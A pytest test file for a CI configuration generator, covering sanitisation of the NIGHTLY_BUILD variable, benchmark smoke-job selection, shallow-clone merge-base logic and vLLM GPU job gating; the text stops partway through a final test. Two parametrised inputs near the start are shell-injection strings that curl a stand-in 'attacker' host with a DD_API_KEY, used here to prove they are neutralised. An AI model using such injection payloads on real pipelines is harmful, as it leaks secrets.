"""Tests for scripts/gen_gitlab_config.py."""

from base64 import b64encode
import fnmatch
from http.client import IncompleteRead
import importlib.util
import io
import json
import pathlib
import shlex
import subprocess
import sys
import types
from unittest import mock

import pytest
import yaml


_SCRIPT_PATH = pathlib.Path(__file__).resolve().parents[2] / "scripts" / "gen_gitlab_config.py"


@pytest.fixture(scope="module")
def gen_gitlab_config_mod():
    # The script parses argv and imports the generator-only ruamel dependency at import time.
    ruamel = types.ModuleType("ruamel")
    yaml = types.ModuleType("ruamel.yaml")
    yaml.YAML = object
    ruamel.yaml = yaml

    spec = importlib.util.spec_from_file_location("gen_gitlab_config", _SCRIPT_PATH)
    assert spec is not None and spec.loader is not None
    module = importlib.util.module_from_spec(spec)
    original_path = list(sys.path)
    with mock.patch.dict(sys.modules, {"ruamel": ruamel, "ruamel.yaml": yaml, spec.name: module}):
        with mock.patch.object(sys, "argv", [str(_SCRIPT_PATH)]):
            spec.loader.exec_module(module)
        try:
            yield module
        finally:
            sys.path[:] = original_path


@pytest.mark.parametrize(
    "value, expected",
    [
        (None, "false"),
        ("", "false"),
        ("false", "false"),
        ("true", "true"),
        ("TRUE", "true"),
        (" true", "false"),
        ("$(curl attacker/$DD_API_KEY)", "false"),
        ('true" && curl attacker/$DD_API_KEY #', "false"),
    ],
)
def test_get_bool_env_only_allows_literal_true(gen_gitlab_config_mod, monkeypatch, value, expected):
    monkeypatch.delenv("NIGHTLY_BUILD", raising=False)
    if value is not None:
        monkeypatch.setenv("NIGHTLY_BUILD", value)

    assert gen_gitlab_config_mod._get_bool_env("NIGHTLY_BUILD") == expected


def test_jobspec_sanitizes_nightly_build_before_script(gen_gitlab_config_mod, monkeypatch):
    monkeypatch.setenv("NIGHTLY_BUILD", "$(curl attacker/$DD_API_KEY)")

    config = str(gen_gitlab_config_mod.JobSpec(name="suite", stage="core"))

    assert '    - export NIGHTLY_BUILD="false"' in config
    assert "$(curl" not in config
    assert "$DD_API_KEY" not in config


@pytest.mark.parametrize(
    "config, message",
    [
        ({"parallelism": 2}, "must use venvs_per_job"),
        ({"ddtest": True, "venvs_per_job": 2}, "shard with ddtest_nodes"),
    ],
)
def test_gen_tests_rejects_unsupported_sharding_controls(gen_gitlab_config_mod, config, message):
    with pytest.raises(ValueError, match=message):
        gen_gitlab_config_mod._gen_tests({"suite": {"type": "test", **config}}, ["suite"])


def test_parallelism_defaults_to_one_job(gen_gitlab_config_mod):
    assert gen_gitlab_config_mod.calculate_parallelism_from_venvs(12) == 1


def _load_needs_testrun(monkeypatch):
    monkeypatch.setenv("GH_TOKEN", "test-token")
    # The GitHub HTML lookup uses lxml. These tests use git or mock the REST API.
    monkeypatch.setitem(sys.modules, "lxml", types.SimpleNamespace(html=None))
    monkeypatch.setattr(sys, "path", sys.path.copy())
    spec = importlib.util.spec_from_file_location("needs_testrun", _SCRIPT_PATH.with_name("needs_testrun.py"))
    assert spec is not None and spec.loader is not None
    needs_testrun = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(needs_testrun)
    monkeypatch.setitem(sys.modules, "needs_testrun", needs_testrun)
    return needs_testrun


def _git(repo, *args):
    subprocess.check_call(
        ["git", "-c", "user.name=CI", "-c", "user.email=ci@example.invalid", "-c", "commit.gpgsign=false", *args],
        cwd=repo,
    )


def test_release_baseline_smoke_skips_when_changed_files_are_unavailable(gen_gitlab_config_mod, monkeypatch):
    needs_testrun = types.ModuleType("needs_testrun")
    needs_testrun.get_checkout_changes = mock.Mock(side_effect=OSError("PR diff unavailable"))
    monkeypatch.setitem(sys.modules, "needs_testrun", needs_testrun)
    monkeypatch.setenv("CI_COMMIT_REF_NAME", "feature")
    monkeypatch.delenv("CI_COMMIT_TAG", raising=False)
    monkeypatch.delenv("NIGHTLY_BUILD", raising=False)
    monkeypatch.delenv("CI_MERGE_REQUEST_TARGET_BRANCH_NAME", raising=False)
    monkeypatch.delenv("GITHUB_BASE_REF", raising=False)
    suites = {"benchmarks::span": {}, "benchmarks::trace_buffer": {}}

    assert gen_gitlab_config_mod._release_baseline_smoke_scenarios(suites) == []
    needs_testrun.get_checkout_changes.assert_called_once_with(branch_base=mock.ANY, target_branch=mock.ANY)


@pytest.mark.parametrize("target_env", [None, "CI_MERGE_REQUEST_TARGET_BRANCH_NAME", "GITHUB_BASE_REF"])
def test_release_baseline_smoke_skips_release_backports(gen_gitlab_config_mod, monkeypatch, target_env):
    monkeypatch.setenv("CI_COMMIT_REF_NAME", "backport-feature")
    monkeypatch.setenv("CI_DEFAULT_BRANCH", "main")
    for name in ("CI_COMMIT_TAG", "NIGHTLY_BUILD", "CI_MERGE_REQUEST_TARGET_BRANCH_NAME", "GITHUB_BASE_REF"):
        monkeypatch.delenv(name, raising=False)
    if target_env is not None:
        monkeypatch.setenv(target_env, "4.13")
    monkeypatch.setitem(sys.modules, "tests.suitespec", types.SimpleNamespace(get_patterns=lambda _: set()))
    needs_testrun = _load_needs_testrun(monkeypatch)
    monkeypatch.setattr(needs_testrun, "check_output", mock.Mock(return_value="a" * 40 + "\n"))
    api = mock.Mock(
        side_effect=[
            [{"number": 123, "base": {"ref": "4.13", "sha": "b" * 40}}],
            {
                "files": [{"filename": "benchmarks/span/scenario.py"}],
                "merge_base_commit": {"sha": "c" * 40},
            },
        ]
    )
    monkeypatch.setattr(needs_testrun, "github_api", api)

    assert gen_gitlab_config_mod._release_baseline_smoke_scenarios({"benchmarks::span": {}}) == []


def test_release_baseline_smoke_trigger_only_needs_generator(gen_gitlab_config_mod):
    class GitLabLoader(yaml.SafeLoader):
        pass

    GitLabLoader.add_constructor("!reference", lambda loader, node: loader.construct_sequence(node))
    module = gen_gitlab_config_mod
    with (module.ROOT / ".gitlab-ci.yml").open() as f:
        pipeline = yaml.load(f, Loader=GitLabLoader)
    artifact = module.RELEASE_BASELINE_SMOKE_GEN.relative_to(module.ROOT).as_posix()
    bridge = pipeline["release-baseline-smoke-trigger"]

    assert bridge["needs"] == [{"job": "tests-gen"}]
    assert bridge["trigger"]["include"] == [{"artifact": artifact, "job": "tests-gen"}]
    assert bridge["trigger"]["strategy"] == "mirror"
    assert artifact in pipeline["tests-gen"]["artifacts"]["paths"]
    assert any(need["job"] == "build linux" for need in pipeline["microbenchmarks"]["needs"])


@pytest.mark.parametrize(
    "path, performance_suites, smoke_scenario",
    [
        ("benchmarks/code_provenance/scenario.py", [], "code_provenance"),
        ("benchmarks/code_provenance/scenario.py", ["benchmarks::span"], "code_provenance"),
        ("benchmarks/flask_streaming/scenario.py", ["benchmarks::flask_streaming"], "flask_streaming"),
        ("ddtrace/_trace/span.py", ["benchmarks::span"], None),
    ],
)
def test_release_baseline_smoke_selection(
    gen_gitlab_config_mod, monkeypatch, tmp_path, path, performance_suites, smoke_scenario
):
    module = gen_gitlab_config_mod
    with (module.BENCHMARKS / "suitespec.yml").open() as f:
        suites = {f"benchmarks::{name}": config for name, config in yaml.safe_load(f)["suites"].items()}
    needs_testrun = types.ModuleType("needs_testrun")
    needs_testrun.get_checkout_changes = lambda **_: ({path}, "HEAD", "main")
    monkeypatch.setitem(sys.modules, "needs_testrun", needs_testrun)
    monkeypatch.setenv("CI_COMMIT_REF_NAME", "feature")
    monkeypatch.delenv("CI_COMMIT_TAG", raising=False)
    monkeypatch.delenv("NIGHTLY_BUILD", raising=False)
    monkeypatch.delenv("CI_MERGE_REQUEST_TARGET_BRANCH_NAME", raising=False)
    monkeypatch.delenv("GITHUB_BASE_REF", raising=False)
    output = tmp_path / "microbenchmarks-gen.yml"
    smoke_output = tmp_path / "release-baseline-smoke-gen.yml"
    monkeypatch.setattr(module, "MICROBENCHMARKS_GEN", output)
    monkeypatch.setattr(module, "RELEASE_BASELINE_SMOKE_GEN", smoke_output)
    monkeypatch.setattr(module, "MICROBENCHMARKS_SLOS", tmp_path / "slos.yml")

    module._gen_benchmarks(suites, performance_suites)
    config = yaml.safe_load(output.read_text())
    smoke_config = yaml.safe_load(smoke_output.read_text())
    assert ("microbenchmarks" in config) == bool(performance_suites)
    assert "release-baseline-smoke" not in config
    if smoke_scenario is None:
        assert set(smoke_config) == {"release-baseline-smoke-noop"}
        noop = smoke_config["release-baseline-smoke-noop"]
        assert noop["when"] == "manual"
        assert noop["allow_failure"] is True
        assert noop["variables"]["GIT_STRATEGY"] == "none"
    else:
        assert smoke_config["release-baseline-smoke"]["variables"]["SCENARIOS"] == smoke_scenario
        assert {"local": ".gitlab/benchmarks/release-baseline-smoke.yml"} in smoke_config["include"]


@pytest.mark.parametrize(
    "path, expected",
    [
        ("benchmarks/base/requirements.txt", None),
        ("benchmarks/base/requirements_scenario.txt", None),
        ("benchmarks/bm/__init__.py", None),
        ("benchmarks/bm/_scenario.py", None),
        (
            "benchmarks/bm/flask_utils.py",
            ["errortracking_flask_sqli", "flask_simple", "flask_sqli", "flask_streaming"],
        ),
        (
            "benchmarks/bm/iast_utils.py",
            [
                "appsec_iast_aspects",
                "appsec_iast_aspects_ospath",
                "appsec_iast_aspects_re_module",
                "appsec_iast_aspects_split",
            ],
        ),
        (
            "benchmarks/bm/utils.py",
            [
                "appsec_iast_aspects",
                "appsec_iast_aspects_ospath",
                "appsec_iast_aspects_re_module",
                "appsec_iast_aspects_split",
                "flask_simple",
                "otel_sdk_span",
                "otel_span",
                "recursive_computation",
                "set_http_meta",
                "span",
                "tracer",
            ],
        ),
    ],
)
def test_release_baseline_smoke_shared_startup_helpers(gen_gitlab_config_mod, monkeypatch, path, expected):
    module = gen_gitlab_config_mod
    safe_yaml = mock.MagicMock()
    safe_yaml.__enter__.return_value.load.side_effect = lambda spec: yaml.safe_load(spec.read_text())
    monkeypatch.setattr(sys.modules["ruamel.yaml"], "YAML", lambda **_: safe_yaml)
    from tests.suitespec import get_suites

    suites = {
        name: config
        for name, config in get_suites().items()
        if name.startswith("benchmarks::") and module._is_enabled_benchmark(config)
    }
    needs_testrun = types.ModuleType("needs_testrun")
    needs_testrun.get_checkout_changes = lambda **_: ({path}, "HEAD", "main")
    monkeypatch.setitem(sys.modules, "needs_testrun", needs_testrun)
    monkeypatch.setenv("CI_COMMIT_REF_NAME", "feature")
    monkeypatch.delenv("CI_COMMIT_TAG", raising=False)
    monkeypatch.delenv("NIGHTLY_BUILD", raising=False)
    monkeypatch.delenv("CI_MERGE_REQUEST_TARGET_BRANCH_NAME", raising=False)
    monkeypatch.delenv("GITHUB_BASE_REF", raising=False)

    if expected is None:
        expected = sorted(name.split("::")[-1] for name in suites)
    if path == "benchmarks/base/requirements_scenario.txt":
        overrides = {manifest.parent.name for manifest in module.BENCHMARKS.glob("*/requirements_scenario.txt")}
        expected = [name for name in expected if name not in overrides]
    assert expected
    assert module._release_baseline_smoke_scenarios(suites) == expected


@pytest.mark.parametrize(
    "lookup",
    [
        "github",
        "shallow-branch",
        "long-shallow-branch",
        "pr-lookup-error",
        "pr-lookup-truncated",
        "explicit-target-lookup-error",
        "compare-error",
        "compare-truncated",
        "compare-limit",
    ],
)
def test_release_baseline_smoke_renamed_helper(gen_gitlab_config_mod, monkeypatch, tmp_path, lookup):
    old_path = "benchmarks/bm/flask_utils.py"
    new_path = "benchmarks/bm/renamed_flask_utils.py"
    suites = {
        "benchmarks::flask_streaming": {"paths": [old_path]},
        "benchmarks::span": {},
    }
    monkeypatch.setenv("CI_COMMIT_REF_NAME", "feature")
    monkeypatch.setenv("CI_DEFAULT_BRANCH", "main")
    for name in ("CI_COMMIT_TAG", "NIGHTLY_BUILD", "CI_MERGE_REQUEST_TARGET_BRANCH_NAME", "GITHUB_BASE_REF"):
        monkeypatch.delenv(name, raising=False)
    target_branch = "main" if lookup == "explicit-target-lookup-error" else None
    if target_branch:
        monkeypatch.setenv("CI_MERGE_REQUEST_TARGET_BRANCH_NAME", target_branch)
    monkeypatch.setitem(sys.modules, "tests.suitespec", types.SimpleNamespace(get_patterns=lambda _: set()))
    needs_testrun = _load_needs_testrun(monkeypatch)

    if lookup == "github":
        monkeypatch.setattr(needs_testrun, "check_output", mock.Mock(return_value="a" * 40 + "\n"))
        changes = {
            "files": [{"filename": new_path, "previous_filename": old_path}],
            "merge_base_commit": {"sha": "c" * 40},
        }
        target_pr = {"number": 123, "base": {"ref": "main", "sha": "b" * 40}}
        api = mock.Mock(side_effect=[[target_pr], changes, changes])
    else:
        repo = tmp_path / "source"
        repo.mkdir()

        def git(*args):
            _git(repo, *args)

        git("init", "-qb", "main")
        if lookup == "compare-error":
            git("commit", "--allow-empty", "-qm", "old target")
        helper = repo / old_path
        helper.parent.mkdir(parents=True)
        helper.write_text("HELPER_VALUE = 1\n")
        git("add", "--", old_path)
        git("commit", "-qm", "base")
        git("checkout", "-qb", "feature")
        git("mv", old_path, new_path)
        git("commit", "-qm", "rename helper")
        clone_depth = "3" if lookup == "compare-error" else "1"
        if lookup == "long-shallow-branch":
            # The merge base is older than the depth-20 checkout plus the first 50 commits fetched.
            clone_depth = "20"
            for _ in range(75):
                git("commit", "--allow-empty", "-qm", "advance branch")
        git("checkout", "-q", "main")
        unrelated = repo / "benchmarks/span/scenario.py"
        unrelated.parent.mkdir(parents=True)
        unrelated.touch()
        git("add", "--", "benchmarks/span/scenario.py")
        git("commit", "-qm", "add unrelated scenario")
        if lookup in ("compare-error", "compare-truncated", "compare-limit"):
            target_sha = subprocess.check_output(["git", "rev-parse", "HEAD"], cwd=repo, text=True).strip()
            comparisons = {
                "compare-error": TimeoutError("GitHub comparison timed out"),
                "compare-truncated": IncompleteRead(b'{"files":'),
                "compare-limit": {"files": [{"filename": f"docs/file-{index}.rst"} for index in range(300)]},
            }
            comparison = comparisons[lookup]
            api = mock.Mock(
                side_effect=[
                    [{"number": 123, "base": {"ref": "main", "sha": target_sha}}],
                    comparison,
                    comparison,
                ]
            )
            monkeypatch.setenv("CI_DEFAULT_BRANCH", "unavailable-default")
        elif lookup in ("pr-lookup-error", "explicit-target-lookup-error"):
            api = mock.Mock(side_effect=TimeoutError("GitHub PR lookup timed out"))
        elif lookup == "pr-lookup-truncated":
            api = mock.Mock(side_effect=IncompleteRead(b"["))
        else:
            api = mock.Mock(return_value=[])
        checkout = tmp_path / "checkout"
        git(
            "clone",
            "-q",
            "--depth",
            clone_depth,
            "--single-branch",
            "--branch",
            "feature",
            repo.as_uri(),
            str(checkout),
        )
        if lookup == "compare-error":
            _git(checkout, "branch", "main", "HEAD~2")
        monkeypatch.chdir(checkout)

    monkeypatch.setattr(needs_testrun, "github_api", api)
    target_unknown = lookup in ("pr-lookup-error", "pr-lookup-truncated")
    expected = [] if target_unknown else ["flask_streaming"]
    assert gen_gitlab_config_mod._release_baseline_smoke_scenarios(suites) == expected
    paths, _, resolved_target = needs_testrun.get_checkout_changes(branch_base="main", target_branch=target_branch)
    assert paths == {old_path, new_path}
    assert resolved_target == (None if target_unknown else "main")


def test_release_baseline_smoke_rejects_incomplete_shallow_merge_base(monkeypatch, tmp_path):
    repo = tmp_path / "source"
    repo.mkdir()
    path = "benchmarks/span/scenario.py"
    scenario = repo / path
    scenario.parent.mkdir(parents=True)

    def git_output(*args, cwd=repo):
        return subprocess.check_output(["git", *args], cwd=cwd, text=True).strip()

    _git(repo, "init", "-qb", "main")
    scenario.write_text("old\n")
    _git(repo, "add", "--", path)
    _git(repo, "commit", "-qm", "old scenario")
    old_base = git_output("rev-parse", "HEAD")
    scenario.write_text("new\n")
    _git(repo, "commit", "-qam", "update scenario on target")
    true_base = git_output("rev-parse", "HEAD")
    _git(repo, "checkout", "-qb", "feature")
    scenario.write_text("old\n")
    _git(repo, "commit", "-qam", "restore old scenario on feature")
    for _ in range(55):
        _git(repo, "commit", "--allow-empty", "-qm", "advance feature branch")

    # Expose the old ancestor through a second parent while the first-parent
    # route to the newer base is outside the shallow checkout.
    tree = git_output("rev-parse", "HEAD^{tree}")
    merge = git_output(
        "-c",
        "user.name=CI",
        "-c",
        "user.email=ci@example.invalid",
        "commit-tree",
        tree,
        "-p",
        "HEAD",
        "-p",
        old_base,
        "-m",
        "merge the old ancestor",
    )
    _git(repo, "update-ref", "refs/heads/feature", merge)
    checkout = tmp_path / "checkout"
    _git(repo, "clone", "-q", "--depth", "2", "--no-single-branch", "--branch", "feature", repo.as_uri(), str(checkout))
    assert git_output("merge-base", "HEAD", true_base, cwd=checkout) == old_base

    monkeypatch.chdir(checkout)
    monkeypatch.setenv("CI_COMMIT_REF_NAME", "feature")
    monkeypatch.setitem(sys.modules, "tests.suitespec", types.SimpleNamespace(get_patterns=lambda _: set()))
    needs_testrun = _load_needs_testrun(monkeypatch)
    api = mock.Mock(
        side_effect=[
            [{"number": 123, "base": {"ref": "main", "sha": true_base}}],
            TimeoutError("GitHub comparison timed out"),
        ]
    )
    monkeypatch.setattr(needs_testrun, "github_api", api)

    assert needs_testrun.get_checkout_changes(branch_base="main") == ({path}, true_base, "main")


@pytest.mark.parametrize(
    "lookup",
    [
        "github-sha",
        "missing-mirror-sha",
        "missing-comparison-base",
        "github-branch",
        "pre-pr",
        "explicit-target",
        "default-target",
        "advanced-pr",
    ],
)
@pytest.mark.parametrize("depth", [None, "3"])
def test_release_baseline_smoke_new_suite_registrations(gen_gitlab_config_mod, monkeypatch, tmp_path, lookup, depth):
    module = gen_gitlab_config_mod
    path = "benchmarks/suitespec.yml"
    enabled = {"type": "microbenchmark", "paths": []}
    old_suites = {
        "span": enabled,
        "flask_streaming": {**enabled, "skip": True},
        "otel_span": enabled,
    }
    new_suites = {
        "span": {**enabled, "paths": ["benchmarks/span/*"]},
        "flask_streaming": enabled,
        "code_provenance": enabled,
        "trace_buffer": {**enabled, "skip": True},
    }
    repo = tmp_path / "source"
    repo.mkdir()
    spec = repo / path
    spec.parent.mkdir()
    _git(repo, "init", "-qb", "main")
    spec.write_text(yaml.safe_dump({"suites": {**old_suites, "flask_streaming": enabled}}))
    _git(repo, "add", "--", path)
    _git(repo, "commit", "-qm", "old target")
    spec.write_text(yaml.safe_dump({"suites": old_suites}))
    _git(repo, "commit", "-qam", "disable Flask streaming")
    merge_base_sha = subprocess.check_output(["git", "rev-parse", "HEAD"], cwd=repo, text=True).strip()
    _git(repo, "checkout", "-qb", "feature")
    spec.write_text(yaml.safe_dump({"suites": new_suites}))
    _git(repo, "commit", "-qam", "enable benchmarks")
    _git(repo, "checkout", "-q", "main")
    spec.write_text(yaml.safe_dump({"suites": {**old_suites, "code_provenance": enabled}}))
    _git(repo, "commit", "-qam", "advance target suite spec")
    target_sha = subprocess.check_output(["git", "rev-parse", "HEAD"], cwd=repo, text=True).strip()
    checkout = tmp_path / "checkout"
    depth_options = ["--depth", depth] if depth else []
    _git(repo, "clone", "-q", *depth_options, "--single-branch", "--branch", "feature", repo.as_uri(), str(checkout))
    # A cached target ref can predate the change that disabled Flask streaming.
    _git(checkout, "update-ref", "refs/remotes/origin/main", "HEAD~2")

    monkeypatch.chdir(checkout)
    monkeypatch.setenv("CI_COMMIT_REF_NAME", "feature")
    default_branch = "main" if lookup in ("pre-pr", "default-target") else "unavailable-default"
    monkeypatch.setenv("CI_DEFAULT_BRANCH", default_branch)
    for name in ("CI_COMMIT_TAG", "NIGHTLY_BUILD", "CI_MERGE_REQUEST_TARGET_BRANCH_NAME", "GITHUB_BASE_REF"):
        monkeypatch.delenv(name, raising=False)
    monkeypatch.setitem(sys.modules, "tests.suitespec", types.SimpleNamespace(get_patterns=lambda _: set()))
    needs_testrun = _load_needs_testrun(monkeypatch)
    if lookup == "pre-pr":
        api = mock.Mock(return_value=[])
    else:
        pr_base = {"ref": "main"}
        if lookup in ("github-sha", "explicit-target", "default-target", "advanced-pr"):
            pr_base["sha"] = target_sha
        elif lookup in ("missing-mirror-sha", "missing-comparison-base"):
            pr_base["sha"] = "f" * 40
        target_pr = {"number": 123, "base": pr_base}
        if lookup in ("explicit-target", "default-target", "advanced-pr", "missing-comparison-base"):
            checkout_sha = subprocess.check_output(["git", "rev-parse", "HEAD"], cwd=checkout, text=True).strip()
            if lookup == "explicit-target":
                monkeypatch.setenv("CI_MERGE_REQUEST_TARGET_BRANCH_NAME", "main")
            open_prs = [target_pr]
            if lookup in ("explicit-target", "default-target"):
                stale_sha = subprocess.check_output(["git", "rev-parse", "HEAD~2"], cwd=checkout, text=True).strip()
                open_prs = [{"number": 122, "base": {"ref": "release", "sha": stale_sha}}, target_pr]
            elif lookup == "advanced-pr":
                _git(repo, "checkout", "-q", "feature")
                _git(repo, "revert", "--no-edit", "HEAD")
                pr_head = subprocess.check_output(["git", "rev-parse", "HEAD"], cwd=repo, text=True).strip()
                assert pr_head != checkout_sha
                target_pr["head"] = {"sha": pr_head}

            def github_api(endpoint, query, *, timeout=None):
                assert timeout == 10
                if endpoint == "/pulls":
                    assert query.get("base") == ("main" if lookup == "explicit-target" else None)
                    return [target_pr] if query.get("base") == "main" else open_prs
                if endpoint == f"/compare/{pr_base['sha']}...{checkout_sha}":
                    comparison_base = "e" * 40 if lookup == "missing-comparison-base" else merge_base_sha
                    return {
                        "files": [{"filename": path}],
                        "merge_base_commit": {"sha": comparison_base},
                    }
                if lookup == "missing-comparison-base" and endpoint == f"/contents/{path}":
                    assert query == {"ref": "e" * 40}
                    remote_suites = {**old_suites, "span": {**enabled, "skip": True}}
                    return {"content": b64encode(yaml.safe_dump({"suites": remote_suites}).encode())}
                raise AssertionError(f"Unexpected GitHub request for {endpoint}")

            api = mock.Mock(side_effect=github_api)
        elif lookup == "missing-mirror-sha":
            api = mock.Mock(side_effect=[[target_pr], TimeoutError("GitHub comparison timed out")])
        else:
            comparison = {"files": [{"filename": path}], "merge_base_commit": {"sha": merge_base_sha}}
            api = mock.Mock(side_effect=[[target_pr], comparison])
    monkeypatch.setattr(needs_testrun, "github_api", api)
    safe_yaml = mock.MagicMock()
    safe_yaml.__enter__.return_value.load.side_effect = yaml.safe_load
    monkeypatch.setattr(sys.modules["ruamel.yaml"], "YAML", lambda **_: safe_yaml)
    output = tmp_path / "microbenchmarks-gen.yml"
    smoke_output = tmp_path / "release-baseline-smoke-gen.yml"
    monkeypatch.setattr(module, "MICROBENCHMARKS_GEN", output)
    monkeypatch.setattr(module, "RELEASE_BASELINE_SMOKE_GEN", smoke_output)
    monkeypatch.setattr(module, "MICROBENCHMARKS_SLOS", tmp_path / "slos.yml")
    suites = {f"benchmarks::{name}": config for name, config in new_suites.items()}

    module._gen_benchmarks(suites, ["benchmarks::span"])

    config = yaml.safe_load(output.read_text())
    assert "microbenchmarks" in config
    assert "release-baseline-smoke" not in config
    smoke_config = yaml.safe_load(smoke_output.read_text())
    expected = "code_provenance flask_streaming"
    if lookup == "missing-comparison-base":
        expected += " span"
    assert smoke_config["release-baseline-smoke"]["variables"]["SCENARIOS"] == expected
    if lookup == "advanced-pr":
        api.assert_any_call(f"/compare/{target_sha}...{checkout_sha}", {"per_page": 1}, timeout=10)


def test_parallelism_gives_each_venv_its_own_job_up_to_the_limit(gen_gitlab_config_mod):
    # A suite with 26 venvs at one per job.
    assert gen_gitlab_config_mod.calculate_parallelism_from_venvs(26, 1) == 26
    assert gen_gitlab_config_mod.calculate_parallelism_from_venvs(30, 1) == 30


def test_parallelism_over_the_limit_fails(gen_gitlab_config_mod):
    with pytest.raises(ValueError, match="need 31 jobs"):
        gen_gitlab_config_mod.calculate_parallelism_from_venvs(31, 1)


@pytest.mark.parametrize(
    "path, ref, nightly, selected, run_gpu",
    [
        ("ddtrace/llmobs/_llmobs.py", "feature", "false", set(), False),
        ("ddtrace/contrib/internal/vllm/patch.py", "feature", "false", set(), True),
        ("ddtrace/llmobs/_contrib/vllm/__init__.py", "feature", "false", set(), True),
        ("ddtrace/llmobs/_integrations/vllm_utils.py", "feature", "false", set(), True),
        ("tests/contrib/vllm/test_api_app.py", "feature", "false", set(), True),
        ("tests/snapshots/tests.contrib.vllm.test_generate.json", "feature", "false", set(), True),
        ("tests/llmobs/suitespec.yml", "feature", "false", set(), True),
        ("tests/requirements_locks/vllm-lock.txt", "feature", "false", set(), True),
        ("tests/requirements_locks/other-lock.txt", "feature", "false", set(), False),
        ("README.md", "main", "false", set(), True),
        ("README.md", "feature", "true", set(), True),
        ("README.md", "feature", "false", {"llmobs::vllm"}, True),
    ],
)
def test_vllm_pr_paths(gen_gitlab_config_mod, monkeypatch, vllm_suites, path, ref, nightly, selected, run_gpu):
    needs_testrun = types.ModuleType("needs_testrun")
    needs_testrun.pr_matches_patterns = lambda patterns, *, merge_queue_suite: any(
        fnmatch.fnmatchcase(path, p) for p in patterns
    )
    monkeypatch.setitem(sys.modules, "needs_testrun", needs_testrun)
    monkeypatch.setenv("CI_COMMIT_REF_NAME", ref)
    monkeypatch.setenv("NIGHTLY_BUILD", nightly)
    monkeypatch.delenv("CI_COMMIT_TAG", raising=False)
    # A broad dependency or CI visibility change would have selected the GPU suite.
    jobs = gen_gitlab_config_mod._apply_pr_paths(vllm_suites, ["llmobs::vllm"], selected, "")
    assert "llmobs::vllm_mocked" in jobs
    assert ("llmobs::vllm" in jobs) is run_gpu


@pytest.fixture
def vllm_suites(monkeypatch):
    with (_SCRIPT_PATH.parents[1] / "tests/llmobs/suitespec.yml").open() as f:
        suitespec = yaml.safe_load(f)["suites"]
    spec_module = types.ModuleType("tests.suitespec")
    spec_module.get_patterns = mock.Mock(return_value=[])
    vllm_env = types.SimpleNamespace(lockfile=pathlib.Path("tests/requirements_locks/vllm-lock.txt"))
    spec_module.get_test_environments = mock.Mock(return_value={"llmobs::vllm": [vllm_env]})
    monkeypatch.setitem(sys.modules, "tests.suitespec", spec_module)
    return {f"llmobs::{name}": suitespec[name] for name in ("vllm", "vllm_mocked")}


@pytest.mark.parametrize(
    "path, message, metadata, run_gpu",
    [
        ("tests/contrib/grpc/test_grpc.py", "test grpc", "valid", False),
        ("tests/contrib/vllm/test_api_app.py", "test vllm", "valid", True),
        ("tests/requirements_locks/vllm-lock.txt", "update lock", "valid", True),
        ("README.md", "doc update\n\nci:llmobs::vllm", "valid", True),
        ("README.md", "doc update\n\nci:all", "valid", True),
        ("README.md", "doc update\n\nitr:noskip", "valid", True),
        ("README.md", "doc update", "missing base", True),
        ("README.md", "doc update", "wrong head", True),
        ("README.md", "doc update", "unknown base", True),
        ("README.md", "doc update", "source parent", True),
        ("README.md", "doc update\n\nci:llmobs::vllm", "shallow incomplete", True),
        ("README.md", "doc update\n\nci:llmobs::vllm", "shallow complete", True),
        ("README.md", "doc update", "shallow complete", False),
    ],
)
@pytest.mark.parametrize("ref", ["mq-working-branch-main-abcdef0", "gh-readonly-queue/main/pr-1"])
def test_vllm_merge_queue_paths(
    gen_gitlab_config_mod, monkeypatch, tmp_path, vllm_suites, path, message, metadata, run_gpu, ref
):
    # Exercise the selector against the real checkout with a synthetic merge commit.
    def git(*args):
        return subprocess.check_output(
            [
                "git",
                "-c",
                "user.name=CI test",
                "-c",
                "user.email=ci@example.invalid",
                "-c",
                "commit.gpgsign=false",
                *args,
            ],
            cwd=tmp_path,
            text=True,
        ).strip()

    git("init", "-q")
    for _ in range(4):
        git("commit", "--allow-empty", "-qm", "base history")
    base = git("rev-parse", "HEAD")
    git("checkout", "-qb", "source")
    changed = tmp_path / path
    changed.parent.mkdir(parents=True, exist_ok=True)
    changed.touch()
    git("add", "--", path)
    git("commit", "-qm", message)
    git("commit", "--allow-empty", "-qm", "source tip")
    source = git("rev-parse", "HEAD")
    git("checkout", "-qb", "queue", base)
    git("merge", "--no-ff", "-qm", "merge queue candidate", "source")
    head = git("rev-parse", "HEAD")

    checkout = tmp_path
    clone_depth = {"shallow incomplete": "2", "shallow complete": "4"}.get(metadata)
    if clone_depth:
        checkout = tmp_path / "checkout"
        git("clone", "-q", "--depth", clone_depth, "--branch", "queue", tmp_path.as_uri(), str(checkout))
        assert git("-C", str(checkout), "rev-parse", "--is-shallow-repository") == "true"
    monkeypatch.chdir(checkout)
    monkeypatch.setenv("CI_COMMIT_REF_NAME", ref)
    monkeypatch.setenv("NIGHTLY_BUILD", "false")
    monkeypatch.delenv("CI_COMMIT_TAG", raising=False)
    monkeypatch.setenv("DDCI_PULL_REQUEST_SOURCE_SHA", "e" * 40 if metadata == "wrong head" else head)
    target_shas = {"missing base": "", "unknown base": "f" * 40, "source parent": source}
    monkeypatch.setenv("DDCI_PULL_REQUEST_TARGET_SHA", target_shas.get(metadata, base))
    needs_testrun = _load_needs_testrun(monkeypatch)
    api = mock.Mock(side_effect=AssertionError("Merge queue selection must not query GitHub"))
    monkeypatch.setattr(needs_testrun, "github_api", api)

    jobs = gen_gitlab_config_mod._apply_pr_paths(vllm_suites, ["llmobs::vllm"], set(), "merge queue candidate")

    api.assert_not_called()
    assert "llmobs::vllm_mocked" in jobs
    assert ("llmobs::vllm" in jobs) is run_gpu


def test_ddtest_requires_a_test_path_for_every_venv(gen_gitlab_config_mod):
    info = gen_gitlab_config_mod.SuiteVenvInfo(
        environment_hashes=("hash-with-path", "hash-without-path"),
        environments=(("hash-with-path", "3.12"), ("hash-without-path", "3.12")),
        ddtest_metadata={
            "hash-with-path": ("first.txt", "tests/internal", "pytest tests/internal", ""),
            "hash-without-path": ("second.txt", "", "pytest tests/internal", ""),
        },
    )

    with pytest.raises(ValueError, match="hash-without-path"):
        gen_gitlab_config_mod._ddtest_module().validate_ddtest_venv_test_locations(
            "internal",
            info.environments,
            {environment_hash: metadata[1] for environment_hash, metadata in info.ddtest_metadata.items()},
        )


@pytest.mark.parametrize("retry_policy", [None, ".retry_on_infrastructure_or_service_failure"])
def test_ddtest_jobs_preserve_the_suite_command(gen_gitlab_config_mod, retry_policy):
    output = io.StringIO()
    ddtest_jobs = gen_gitlab_config_mod._ddtest_module()
    metadata = {
        "env123": (
            "tests/requirements_locks/env123.txt",
            "tests/tracer/**/test*.py",
